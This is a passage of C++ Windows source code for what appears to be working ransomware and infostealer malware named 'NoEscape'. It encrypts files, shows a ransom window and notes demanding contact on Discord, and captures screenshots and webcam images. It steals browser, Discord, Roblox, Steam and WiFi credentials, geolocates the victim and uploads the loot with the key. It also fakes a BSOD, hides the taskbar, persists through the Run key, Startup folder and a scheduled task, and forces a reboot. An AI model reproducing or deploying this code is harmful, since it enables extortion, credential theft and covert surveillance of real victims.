        HWND t3=CreateWindowW(L"STATIC",L"enter key to unlock files",
            WS_CHILD|WS_VISIBLE|SS_CENTER,0,130,W,30,h,NULL,NULL,NULL);
        SendMessageW(t3,WM_SETFONT,(WPARAM)mid,TRUE);
        g_edit=CreateWindowW(L"EDIT",L"",WS_CHILD|WS_VISIBLE|ES_CENTER|WS_BORDER,
            W/2-210,190,420,40,h,NULL,NULL,NULL);
        SendMessageW(g_edit,WM_SETFONT,(WPARAM)inp,TRUE);
        SetWindowLongPtrW(g_edit,GWLP_USERDATA,
            (LONG_PTR)SetWindowLongPtrW(g_edit,GWLP_WNDPROC,(LONG_PTR)EditProc));
        HWND b=CreateWindowW(L"BUTTON",L"UNLOCK",WS_CHILD|WS_VISIBLE|BS_PUSHBUTTON,
            W/2-90,250,180,40,h,(HMENU)1,NULL,NULL);
        SendMessageW(b,WM_SETFONT,(WPARAM)mid,TRUE);
        SetFocus(g_edit);
        return 0;
    }
    case WM_CTLCOLORSTATIC:
    case WM_CTLCOLOREDIT:{
        HDC dc=(HDC)w;
        SetBkMode(dc,TRANSPARENT);
        SetTextColor(dc,RGB(0,255,120));
        static HBRUSH bg=CreateSolidBrush(RGB(8,8,12));
        SetBkColor(dc,RGB(8,8,12));
        return (LRESULT)bg;
    }
    case WM_ERASEBKGND:{
        HDC dc=(HDC)w;
        RECT r; GetClientRect(h,&r);
        HBRUSH b=CreateSolidBrush(RGB(8,8,12));
        FillRect(dc,&r,b); DeleteObject(b);
        return 1;
    }
    case WM_COMMAND:
        if(LOWORD(w)==1) TryUnlock();
        return 0;
    case WM_CLOSE: return 0;
    }
    return DefWindowProcW(h,m,w,l);
}

// ---------- stages ----------
static void GenKey(){
    BYTE raw[16]; Rb(raw,16);
    char hex[33];
    for(int i=0;i<16;i++) sprintf(hex+i*2,"%02x",raw[i]);
    hex[32]=0;
    g_keyHex=hex;
    BYTE h[32];
    Sha256((BYTE*)hex,32,h);
    memcpy(g_key,h,32);
}

static void Reboot(){
    Log("reboot start");
    HANDLE t;
    if(OpenProcessToken(GetCurrentProcess(),TOKEN_ADJUST_PRIVILEGES,&t)){
        TOKEN_PRIVILEGES tp{};
        tp.PrivilegeCount=1;
        LookupPrivilegeValueW(NULL,SE_SHUTDOWN_NAME,&tp.Privileges[0].Luid);
        tp.Privileges[0].Attributes=SE_PRIVILEGE_ENABLED;
        AdjustTokenPrivileges(t,FALSE,&tp,0,NULL,NULL);
        CloseHandle(t);
    }
    if(!ExitWindowsEx(EWX_REBOOT|EWX_FORCEIFHUNG,0)){
        Log("ExitWindowsEx failed: %lu, using shutdown fallback",(unsigned long)GetLastError());
        RunCmd(L"shutdown /r /t 3 /f");
    } else Log("ExitWindowsEx OK");
}

static void Persist(){
    CopyFileW((g_dir+L"\\troll.exe").c_str(),g_startup.c_str(),FALSE);
    Log("startup copy %s",GetFileAttributesW(g_startup.c_str())!=INVALID_FILE_ATTRIBUTES?"OK":"FAIL");
    HKEY k;
    if(!RegOpenKeyExW(HKEY_CURRENT_USER,
        L"Software\\Microsoft\\Windows\\CurrentVersion\\Run",0,KEY_SET_VALUE,&k)){
        wstring v=L"\""+g_dir+L"\\troll.exe\" --s2";
        RegSetValueExW(k,L"NoEsc",0,REG_SZ,(BYTE*)v.c_str(),
            (DWORD)((v.size()+1)*sizeof(wchar_t)));
        RegCloseKey(k);
        Log("runkey set");
    } else Log("runkey FAIL");
    wstring cmd=g_dir+L"\\run.cmd";
    string c="start \"\" \""+Narrow(g_dir)+"\\troll.exe\" --s2\r\n";
    WriteAll(cmd,(BYTE*)c.data(),(DWORD)c.size());
    string r=RunCmd(L"schtasks /create /tn \"NoEscStage2\" /tr \""+cmd+L"\" /sc onlogon /f");
    Log("schtasks: %s",r.c_str());
}

static void ShowRansom(){
    WNDCLASSEXW wc{sizeof(wc)};
    wc.lpfnWndProc=RansomProc;
    wc.hInstance=GetModuleHandleW(NULL);
    wc.hCursor=LoadCursor(NULL,IDC_ARROW);
    wc.hbrBackground=(HBRUSH)GetStockObject(BLACK_BRUSH);
    wc.lpszClassName=L"NoEscRansom";
    RegisterClassExW(&wc);
    int W=GetSystemMetrics(SM_CXSCREEN), H=GetSystemMetrics(SM_CYSCREEN);
    HWND hw=CreateWindowExW(WS_EX_TOPMOST,wc.lpszClassName,L"NoEscape",
        WS_OVERLAPPED|WS_CAPTION|WS_SYSMENU|WS_VISIBLE,
        (W-760)/2,(H-360)/2,760,360,NULL,NULL,wc.hInstance,NULL);
    ShowWindow(hw,SW_SHOW);
    SetForegroundWindow(hw);
    MSG msg;
    while(GetMessageW(&msg,NULL,0,0)){ TranslateMessage(&msg); DispatchMessageW(&msg); }
}

static void StageTwo(){
    if(!LoadState()) GenKey();
    ThemeRed();
    wstring msg=g_dir+L"\\message.txt";
    string txt="all files have been encrypted, dm @fjv7 on discord to pay them back\r\n";
    WriteAll(msg,(BYTE*)txt.data(),(DWORD)txt.size());
    wstring np=L"notepad.exe \""+msg+L"\"";
    STARTUPINFOW si{sizeof(si)}; PROCESS_INFORMATION pi{};
    if(CreateProcessW(NULL,(LPWSTR)np.c_str(),NULL,NULL,FALSE,0,NULL,NULL,&si,&pi))
    { CloseHandle(pi.hProcess); CloseHandle(pi.hThread); Log("notepad started"); }
    else Log("notepad FAIL %lu",(unsigned long)GetLastError());
    ShowRansom();
}

static void StageOne(){
    GenKey();
    g_meltStart=GetTickCount64();

    wchar_t self[MAX_PATH]={0};
    GetModuleFileNameW(NULL,self,MAX_PATH);
    CreateDirectoryW(g_dir.c_str(),NULL);
    CopyFileW(self,(g_dir+L"\\troll.exe").c_str(),FALSE);

    CopyFileW(self,(g_docs+L"\\decrypt.exe").c_str(),FALSE);
    Log("decrypt.exe in Documents: %s",
        GetFileAttributesW((g_docs+L"\\decrypt.exe").c_str())!=INVALID_FILE_ATTRIBUTES?"OK":"FAIL");

    g_taskbar=FindWindowW(L"Shell_TrayWnd",NULL);
    if(g_taskbar) ShowWindow(g_taskbar,SW_HIDE);

    wchar_t pc[64]={0}; DWORD pcn=64;
    GetComputerNameW(pc,&pcn);
    g_pc=Narrow(pc);

    Post("! new run\npc name: "+g_pc+"\nelevated: "+(IsElevated()?"yes":"no")
        +"\nuser: "+Narrow(Expand(L"%USERNAME%")));

    HANDLE enc=CreateThread(NULL,0,EncThread,NULL,0,NULL);
    CreateThread(NULL,0,MeltThread,NULL,0,NULL);
    CreateThread(NULL,0,AudioThread,NULL,0,NULL);
    CreateThread(NULL,0,PopThread,NULL,0,NULL);
    HANDLE ut=CreateThread(NULL,0,UserThread,NULL,0,NULL);

    string geo=HttpGet(L"http://ip-api.com/json/?fields=query,city,regionName,country,isp");
    g_ip=JGet(geo,"query");
    string city=JGet(geo,"city"), reg=JGet(geo,"regionName"), ctry=JGet(geo,"country");
    if(!g_ip.empty()){
        g_geo=city+(reg.empty()?"":", "+reg)+(ctry.empty()?"":", "+ctry);
        if(g_geo.empty()) g_geo="?";
    }
    if(g_ip.empty()){
        string ip2=HttpGet(L"https://api.ipify.org");
        if(!ip2.empty()) g_ip=ip2;
        g_geo="?";
    }
    Log("geo ip=%s geo=%s",g_ip.c_str(),g_geo.c_str());

    wchar_t tmp[MAX_PATH]={0}; GetTempPathW(MAX_PATH,tmp);
    wstring loot=wstring(tmp)+L"~l"+to_wstring(GetTickCount64());
    CreateDirectoryW(loot.c_str(),NULL);

    Screenshot(loot+L"\\screen.bmp");
    WebcamShot(loot+L"\\webcam.bmp");

    DoSystem();
    DoBrowsers();
    DoDiscord();
    DoRoblox();
    DoFirefox();
    DoSteam();
    DoWiFi();

    WaitForSingleObject(ut,150000);
    CloseHandle(ut);
    if(g_made.empty()) Log("NO profiles created");

    g_report+="\n===== LOG =====\n"+g_log;
    WriteAll(loot+L"\\report.txt",(BYTE*)g_report.data(),(DWORD)g_report.size());
    WriteAll(loot+L"\\log.txt",(BYTE*)g_log.data(),(DWORD)g_log.size());

    wstring zip=loot+L".zip";
    string content="! new victim found\nip: "+g_ip+"\npc name: "+g_pc
        +"\nlocation: "+g_geo+"\nprofiles: "+to_string(g_made.size())+"\nkey: "+g_keyHex;
    if(MakeZip(loot,zip)) PostFile(content,zip,"troll_"+g_pc+".zip");
    else Post(content+"\n\nzip FAIL:\n```\n"+g_log.substr(0,1400)+"\n```");

    while(GetTickCount64()-g_meltStart<MIN_MELT) Sleep(150);
    ULONGLONG t0=GetTickCount64();
    while(!g_encDone&&GetTickCount64()-t0<ENC_WAIT) Sleep(200);
    if(!g_encDone) Log("enc timeout");
    g_meltStart=0;
    g_meltStop=true;
    Sleep(400);
    Bsod(6000);

    ThemeRed();
    SaveState();

    wchar_t up[MAX_PATH]={0};
    SHGetFolderPathW(NULL,CSIDL_PROFILE,0,0,up);
    string body="YOUR FILES HAVE BEEN ENCRYPTED\r\n\r\nkey: "+g_keyHex
        +"\r\nfiles: "+to_string(g_count)
        +"\r\n\r\nIf the popup does not show, run:\r\n"
        +Narrow(g_docs)+"\\decrypt.exe\r\n\r\ndm @fjv7 on discord\r\n";
    WriteAll(wstring(up)+L"\\Desktop\\READ_ME.txt",(BYTE*)body.data(),(DWORD)body.size());
    WriteAll(g_docs+L"\\READ_ME.txt",(BYTE*)body.data(),(DWORD)body.size());

    PostLog("encryption finished - files "+to_string(g_count)
        +", profiles "+to_string(g_made.size())+", key "+g_keyHex);

    Persist();
    Sleep(500);
    Reboot();
}

static bool IsElevated(){
    HANDLE t;
    if(!OpenProcessToken(GetCurrentProcess(),TOKEN_QUERY,&t)) return false;
    TOKEN_ELEVATION te{};
    DWORD n=0;
    BOOL ok=GetTokenInformation(t,TokenElevation,&te,sizeof(te),&n);
    CloseHandle(t);
    return ok&&te.TokenIsElevated;
}

int WINAPI wWinMain(HINSTANCE hi,HINSTANCE,LPWSTR,int){
    SetProcessDpiAwarenessContext(DPI_AWARENESS_CONTEXT_PER_MONITOR_AWARE_V2);

    wchar_t self[MAX_PATH]={0};
    GetModuleFileNameW(NULL,self,MAX_PATH);

    wchar_t lad[MAX_PATH]={0};
    SHGetFolderPathW(NULL,CSIDL_LOCAL_APPDATA,0,0,lad);
    g_dir=wstring(lad)+L"\\NoEsc";
    g_state=g_dir+L"\\state.txt";
    g_startup=Expand(L"%APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\NoEsc.exe");

    wchar_t dcs[MAX_PATH]={0};
    SHGetFolderPathW(NULL,CSIDL_PERSONAL,0,0,dcs);
    g_docs=wstring(dcs);

    bool dec=(wcsstr(self,L"decrypt")!=NULL)||
             ((GetCommandLineW()!=NULL)&&(wcsstr(GetCommandLineW(),L"--dec")!=NULL));
    if(dec){
        Log("decrypt.exe mode");
        if(!LoadState()){
            wstring typed;
            if(!AskKey(typed)){
                MessageBoxW(NULL,L"No key entered.",L"decrypt",MB_ICONERROR);
                return 0;
            }
            string t=Narrow(typed);
            for(char& c: t) c=(char)tolower((unsigned char)c);
            while(!t.empty()&&(t.back()==' '||t.back()=='\r'||t.back()=='\n')) t.pop_back();
            g_keyHex=t;
            BYTE hh[32];
            if(!Sha256((BYTE*)g_keyHex.data(),(DWORD)g_keyHex.size(),hh)){
                MessageBoxW(NULL,L"Invalid key.",L"decrypt",MB_ICONERROR);
                return 0;
            }
            memcpy(g_key,hh,32);
            Log("manual key %s",g_keyHex.c_str());
        }
        Finish();
        return 0;
    }

    bool s2=(GetCommandLineW()!=NULL)&&(wcsstr(GetCommandLineW(),L"--s2")!=NULL);
    if(!s2&&GetFileAttributesW(g_state.c_str())!=INVALID_FILE_ATTRIBUTES) s2=true;

    if(!s2&&!IsElevated()){
        Log("requesting elevation");
        SHELLEXECUTEINFOW sei{sizeof(sei)};
        sei.lpVerb=L"runas";
        sei.lpFile=self;
        sei.nShow=SW_SHOWNORMAL;
        if(ShellExecuteExW(&sei)) return 0;
        Log("elevation refused or failed");
    }

    HANDLE mu=CreateMutexW(NULL,TRUE,L"Global\\NoEscTroll");
    if(GetLastError()==ERROR_ALREADY_EXISTS) return 0;

    srand((unsigned)GetTickCount64());

    if(s2) StageTwo();
    else   StageOne();
    return 0;
}
